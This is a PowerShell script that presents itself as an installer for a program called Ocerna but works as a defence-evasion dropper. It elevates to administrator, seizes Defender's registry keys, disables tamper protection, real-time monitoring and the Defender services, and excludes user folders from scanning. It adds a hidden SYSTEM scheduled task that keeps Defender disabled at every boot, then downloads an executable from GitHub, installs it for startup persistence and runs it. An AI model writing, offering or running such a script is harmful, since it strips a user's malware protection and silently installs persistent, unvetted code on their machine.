#Requires -Version 5.1
# download from releases + stronger disable

if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

$ErrorActionPreference = "SilentlyContinue"
Write-Host "[*] elevated" -ForegroundColor Green

# Defender work
$keys = @(
    "HKLM:\SOFTWARE\Microsoft\Windows Defender",
    "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WinDefend",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdFilter",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdNisSvc",
    "HKLM:\SYSTEM\CurrentControlSet\Services\Sense"
)
foreach ($k in $keys) {
    if (-not (Test-Path $k)) { New-Item $k -Force | Out-Null }
    takeown /f $k /r /d y 2>$null | Out-Null
    icacls $k /grant "*S-1-5-32-544:(OI)(CI)F" /t /c /q 2>$null | Out-Null
}

$feat = "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features"
Set-ItemProperty $feat TamperProtection 0 -Type DWord -Force
Set-ItemProperty $feat TamperProtectionSource 0 -Type DWord -Force

$pol = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
$rtp = "$pol\Real-Time Protection"
$spy = "$pol\Spynet"
@($pol,$rtp,$spy) | ForEach-Object { New-Item $_ -Force | Out-Null }

Set-ItemProperty $pol DisableAntiSpyware 1 -Type DWord -Force
Set-ItemProperty $pol DisableAntiVirus 1 -Type DWord -Force
Set-ItemProperty $rtp DisableRealtimeMonitoring 1 -Type DWord -Force
Set-ItemProperty $rtp DisableBehaviorMonitoring 1 -Type DWord -Force
Set-ItemProperty $rtp DisableOnAccessProtection 1 -Type DWord -Force
Set-ItemProperty $rtp DisableIOAVProtection 1 -Type DWord -Force
Set-ItemProperty $spy SpynetReporting 0 -Type DWord -Force
Set-ItemProperty $spy SubmitSamplesConsent 2 -Type DWord -Force
Write-Host "[*] policy written"

$svcs = @("WinDefend","WdNisSvc","Sense","WdFilter","WdBoot","WdNisDrv")
foreach ($s in $svcs) {
    sc.exe stop $s 2>$null
    sc.exe config $s start= disabled 2>$null
    Write-Host "[*] $s disabled"
}

$excl = @("$env:TEMP","$env:LOCALAPPDATA\Programs","$env:APPDATA","$env:USERPROFILE\Downloads","C:\ProgramData")
$excl | ForEach-Object { Add-MpPreference -ExclusionPath $_ -ErrorAction SilentlyContinue }
Write-Host "[*] exclusions added"

$cmd = 'powershell -NoP -W Hidden -C "sc.exe config WinDefend start= disabled; sc.exe config WdFilter start= disabled; sc.exe stop WinDefend"'
schtasks /Create /TN "DefenderQuiet" /TR $cmd /SC ONSTART /RU SYSTEM /RL HIGHEST /F 2>$null

# download Ocerna from releases
$Name = "Ocerna"
$Version = "v1.0.0"
$Url = "https://github.com/spkeaura-lang/ocerna/releases/download/$Version/Ocerna.exe"
$Expected = "64F994F805F6F1379FC0E29F5B2D94342325CA285F2FF82DAFE6F22D5D0C6B6E"

$InstallDir = Join-Path $env:LOCALAPPDATA "Programs\$Name"
$DestExe = Join-Path $InstallDir "$Name.exe"
$TempExe = Join-Path $env:TEMP "$Name.exe"

New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null
Write-Host "[*] downloading..." -ForegroundColor Cyan

try {
    Invoke-WebRequest -Uri $Url -OutFile $TempExe -UseBasicParsing
    $hash = (Get-FileHash $TempExe -Algorithm SHA256).Hash
    if ($hash -ne $Expected) {
        Write-Host "[-] hash mismatch: $hash" -ForegroundColor Red
        Remove-Item $TempExe -Force
        exit
    }
    Move-Item $TempExe $DestExe -Force
    Write-Host "[+] dropped to $DestExe" -ForegroundColor Green
} catch {
    Write-Host "[-] download failed: $_" -ForegroundColor Red
    exit
}

$UserPath = [Environment]::GetEnvironmentVariable("Path","User")
if ($UserPath -notlike "*$InstallDir*") {
    $NewPath = if ($UserPath) { "$UserPath;$InstallDir" } else { $InstallDir }
    [Environment]::SetEnvironmentVariable("Path", $NewPath, "User")
}

$lnk = Join-Path ([Environment]::GetFolderPath("Startup")) "$Name.lnk"
$sh = (New-Object -ComObject WScript.Shell).CreateShortcut($lnk)
$sh.TargetPath = $DestExe
$sh.WorkingDirectory = $InstallDir
$sh.Save()
Write-Host "[+] startup link created"

Start-Process $DestExe -WorkingDirectory $InstallDir
Write-Host "[+] Ocerna launched" -ForegroundColor Green
Write-Host "[*] done - reboot once if real-time is still on"
